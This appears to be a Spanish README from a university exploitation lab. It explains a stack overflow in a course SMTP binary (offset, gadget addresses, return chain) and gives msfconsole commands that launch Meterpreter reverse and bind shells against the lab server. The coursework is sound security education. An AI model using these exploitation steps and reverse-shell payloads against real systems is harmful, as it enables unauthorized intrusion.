# Parte 3 — Módulo de explotación para Metasploit

Módulo Ruby que explota remotamente el desbordamiento de pila del servidor
`smtp2.64.bin` y entrega cualquier payload nativo de Linux x64 (validado con
Meterpreter).

## Resumen de la vulnerabilidad

- `read_data()` (alcanzable tras `MAIL FROM` → `RCPT TO` → `DATA`) usa
  `scanf("%s", buf)` sin límite sobre un buffer de 384 bytes (`rbp-0x180`).
  La función **no tiene canary**, así que se puede sobrescribir la dirección de
  retorno. **Offset = 384 + 8 (rbp) = 392**.
- El binario incluye `execute_cmd()` en `0x401b86`, que ejecuta
  `system("/bin/sh")`. Al servirse con `socat ... EXEC:./smtp2.64.bin`, la shell
  hereda el socket como stdin/stdout → shell remota.
- El token del `scanf` empieza por `"." + "\x00"`: se copia entero (no contiene
  espacios), pero el `strcmp(buf, ".")` posterior se detiene en el `\x00` y la
  función sale del bucle ejecutando `leave; ret`.
- Cadena de retorno: gadget `ret` (`0x401016`, realinea la pila a 16 bytes) →
  `execute_cmd()`.

La primitiva resultante es ejecución de comandos sobre el socket, que el módulo
convierte en "cualquier payload" mediante **CmdStager**.

## Despliegue del objetivo (entorno de pruebas)

```bash
# En la máquina víctima, servir el binario por TCP:
socat TCP-LISTEN:4213,reuseaddr,fork EXEC:./smtp2.64.bin
```

## Instalación del módulo en un Metasploit estándar/limpio

No requiere ninguna configuración especial del entorno. Basta con copiarlo al
directorio de módulos de usuario:

```bash
mkdir -p ~/.msf4/modules/exploits/linux/smtp
cp smtp2_64.rb ~/.msf4/modules/exploits/linux/smtp/
```

## Uso (validación con Meterpreter)

### Contra el servidor del profesor (Grupo 13)

El binario se sirve en `10.6.31.40`, puerto `42XX` con `XX` = nº de grupo.
Para el **grupo 13 → puerto 4213**.

```bash
msfconsole -q
msf6 > reload_all
msf6 > use exploit/linux/smtp/smtp2_64
msf6 exploit(...) > set RHOSTS 10.6.31.40
msf6 exploit(...) > set RPORT 4213
msf6 exploit(...) > set PAYLOAD linux/x64/meterpreter/reverse_tcp
msf6 exploit(...) > set LHOST <tu_IP_en_la_red_del_laboratorio>
msf6 exploit(...) > set LPORT 4444
msf6 exploit(...) > run
...
[*] Meterpreter session 1 opened
meterpreter > getuid
meterpreter > sysinfo
```

> `LHOST` debe ser la IP de **tu** máquina atacante en la red del laboratorio
> (la dirección a la que Meterpreter se conecta de vuelta), no `127.0.0.1`.
> Si la conexión inversa no llega (enrutado/firewall), usar un payload *bind*:
> `set PAYLOAD linux/x64/meterpreter/bind_tcp` y `set RPORT_PAYLOAD <puerto>`.

### Prueba local (validación en entorno limpio)

Para validar el módulo en una instalación estándar de Metasploit sin depender
de la red del laboratorio, basta con servir el binario de la Parte 2 en local y
apuntar a `127.0.0.1`. Esto cumple el requisito del enunciado ("entorno limpio
con instalación estándar de Metasploit, sin depender de configuraciones
particulares del entorno de desarrollo"):

```bash
# Servir el binario de la Parte 2 en local:
socat TCP-LISTEN:4213,reuseaddr,fork EXEC:./smtp2.64.bin
```
```bash
set RHOSTS 127.0.0.1
set RPORT 4213
set LHOST 127.0.0.1
set LPORT 4444
run
```

## Otros payloads soportados (ejemplos)

El objetivo es Linux x64, así que es compatible con cualquier payload nativo
de esa plataforma. Ejemplos:

```
set PAYLOAD linux/x64/shell/reverse_tcp
set PAYLOAD linux/x64/shell_reverse_tcp
set PAYLOAD linux/x64/meterpreter/bind_tcp
```

## Opciones relevantes

| Opción              | Por defecto                        | Descripción                                                      |
|---------------------|------------------------------------|------------------------------------------------------------------|
| `RHOSTS` / `RPORT`  | — / `4213`                         | Objetivo.                                                        |
| `PAYLOAD`           | `linux/x64/meterpreter/reverse_tcp`| Payload a ejecutar.                                              |
| `CMDSTAGER::FLAVOR` | `printf`                           | Método del stager (escribe el ELF con `printf`, sin red).        |

El *flavor* `printf` del CmdStager escribe el ELF del payload en `/tmp` byte a
byte con comandos `printf`, sin depender de que la víctima tenga `wget`/`curl`
ni conectividad saliente adicional, lo que satisface el requisito de no
depender de configuraciones particulares del entorno.

## Comprobación previa (sin Metasploit)

El exploit base en Python (`../Parte2/exploit.py`) y la secuencia reproducida
por este módulo se validaron contra el binario servido con socat, obteniendo
ejecución de comandos (`id`, `uname -a`).
